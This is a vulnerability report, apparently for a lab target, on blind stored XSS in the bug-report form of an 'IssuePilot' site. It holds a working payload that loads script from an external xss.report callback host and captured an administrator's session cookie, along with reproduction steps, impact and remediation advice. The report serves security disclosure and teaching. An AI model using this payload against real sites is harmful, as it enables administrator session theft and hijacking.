## Title
Blind XSS - IssuePilot Bug Report Submission

## Description
A Blind Cross-Site Scripting (XSS) vulnerability was identified in the IssuePilot bug-report submission functionality. User-submitted content is stored and executes JavaScript when an administrator views the submitted report. The execution is confirmed through callbacks received by the external XSS reporting service.

**Affected URL:** https://issuepilot.pwnedbox.site/submit.php  
**Execution URL:** https://issuepilot.pwnedbox.site/admin/view.php?id=2

## Steps to Reproduce
1. Open the IssuePilot bug-report submission page.
2. Insert the XSS payload into the bug-report fields.
3. Submit the report.
4. Wait for an administrator to review the submitted report.
5. Check the XSS.Report dashboard for incoming callbacks.

## POC (Proof of Concept)

**Submission URL:** https://issuepilot.pwnedbox.site/submit.php

**Execution URL:** https://issuepilot.pwnedbox.site/admin/view.php?id=2

**Payload:**
```html
'"><script src=https://xss.report/c/hakama69></script>
```

**Observed Result:**

- When the administrator viewed the submitted report, the injected JavaScript executed in the administrator's browser.
- XSS.Report received callbacks originating from the administrative report-view page.
- The provided callback evidence indicates that the `PHPSESSID` cookie was captured. The session cookie value is intentionally redacted.
- The callback details identified the referring page as `https://issuepilot.pwnedbox.site/admin/dashboard.php`.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/1bd4eb9a-06ab-40ce-9aa0-ce7ba9db596a" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/75766805-2567-4afb-a6c0-88a43268b4d9" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/abb2e24b-637a-42dc-8f32-ddd4d74963e2" />

## Impact
An attacker could submit a malicious bug report that executes JavaScript when an administrator views it. This could compromise the security of the administrative interface.

Potential impact includes:
- Exposure of administrator session cookies, as indicated by the provided callback evidence.
- Potential session hijacking if the captured cookie is valid and usable.
- Unauthorized actions within the administrator's session, depending on session protections.
- Exposure of sensitive information accessible through the administrator interface.

## Remediation
1. Apply context-aware output encoding whenever user-submitted report data is displayed.
2. Treat all submitted fields as untrusted input and prevent them from being interpreted as executable HTML or JavaScript.
3. Use an allowlist-based HTML sanitizer if HTML input is required.
4. Implement a restrictive Content Security Policy (CSP) to reduce the impact of script injection.
5. Configure session cookies with `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
6. Invalidate potentially exposed administrator sessions and review session-management controls.
